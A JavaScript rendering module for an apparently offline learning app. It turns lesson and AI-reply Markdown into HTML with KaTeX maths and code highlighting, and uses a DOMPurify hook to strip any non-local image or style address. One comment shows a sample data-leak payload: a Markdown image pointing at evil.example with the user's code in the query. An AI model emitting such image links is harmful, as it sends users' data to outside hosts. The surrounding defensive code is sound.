// Markdown with maths. marked, DOMPurify, KaTeX and highlight.js are bundled in /static/vendor
// and loaded as classic scripts, so they are globals here.

import { el } from "./dom.js";

// Nothing in a lesson or an AI reply may load from the internet: a picture address can carry data out
// (for example ![x](https://evil.example/?q=<your code>)), and the app must work offline anyway.
// A picture or sound that is not part of the app is replaced by its description.
const LOCAL_ADDRESS = /^(?:\/(?!\/)|\.{0,2}\/|#|data:image\/(?:png|gif|jpeg|webp);|blob:)/i;
DOMPurify.addHook("afterSanitizeAttributes", (node) => {
  for (const name of ["src", "srcset", "poster", "background"]) {
    const value = node.getAttribute?.(name);
    if (value && !LOCAL_ADDRESS.test(value.trim())) {
      node.removeAttribute(name);
      if (node.tagName === "IMG") node.setAttribute("alt", `[picture not loaded: ${node.getAttribute("alt") || "no description"}]`);
    }
  }
  const style = node.getAttribute?.("style");
  if (style && /url\s*\(|image-set|@import/i.test(style)) node.removeAttribute("style");
});

// Protect $...$ and $$...$$ from the Markdown parser, then render them with KaTeX.
// \$ is an escaped dollar sign (money), not maths. It can also be inside a formula:
// $16 \times \$3 = \$48$. Code spans and fences are left alone.
// A grade from the AI, as Markdown. A small local model often puts only one line break between
// the score line and the rubric lines; Markdown joins such lines into one paragraph. Here each line
// stays a line: a blank line after the score, and a hard line break at every other single break
// (not inside code).
export function gradeMarkdown(text) {
  return (text || "").split(/(```[\s\S]*?```)/g).map((part, i) => (i % 2 ? part : part
    .replace(/^(\s*\**Score:[^\n]*)\n(?!\n)/im, "$1\n\n")
    .replace(/([^\n])\n(?=[^\n])/g, "$1  \n"))).join("");
}

export function renderMarkdown(md, target) {
  const stash = [];
  // Step 1: swap each formula for a @@MATHn@@ marker. The split keeps the code parts at the odd
  // positions; they are not changed.
  const parts = (md || "").split(/(```[\s\S]*?```|`[^`\n]*`)/g);
  const protectedMd = parts.map((part, i) => {
    if (i % 2 === 1) return part;
    return part
      .replace(/(?<!\\)\$\$([\s\S]+?)(?<!\\)\$\$/g, (_, tex) => `@@MATH${stash.push({ tex, display: true }) - 1}@@`)
      .replace(/(?<!\\)\$((?:\\\$|[^\s$])(?:(?:\\\$|[^$\n])*?(?:\\\$|[^\s$\\]))?)\$/g, (_, tex) => `@@MATH${stash.push({ tex, display: false }) - 1}@@`);
  }).join("");
  // Step 2: Markdown to HTML, then remove anything unsafe (a lesson or an AI reply can hold any HTML).
  // data-block is kept: it marks where a lesson's exercises go (pages/lesson.js).
  let html = marked.parse(protectedMd);
  html = DOMPurify.sanitize(html, { ADD_ATTR: ["data-block"] });
  // Step 3: put the formulas back as KaTeX HTML. If KaTeX fails, show the formula as plain text.
  html = html.replace(/@@MATH(\d+)@@/g, (_, n) => {
    const { tex, display } = stash[+n];
    try { return katex.renderToString(tex, { displayMode: display, throwOnError: false }); }
    catch (e) { return tex.replace(/&/g, "&amp;").replace(/</g, "&lt;"); }
  });
  target.innerHTML = html;
  // Step 4: colour the code blocks.
  target.querySelectorAll("pre code").forEach((c) => {
    // Remember the fence the author wrote: highlighting renames e.g. `py` to `language-python`,
    // and only ```python / ```js / ```sql fences become runnable (```py stays read-only).
    c.dataset.fence = [...c.classList].find((k) => k.startsWith("language-")) || "";
    try { hljs.highlightElement(c); } catch (e) { /* unknown language */ }
  });
}

// Short text (quiz questions/options) with inline Markdown such as `code`.
export function inlineMd(text) {
  const span = el("span");
  span.innerHTML = DOMPurify.sanitize(marked.parseInline(text || ""));
  return span;
}
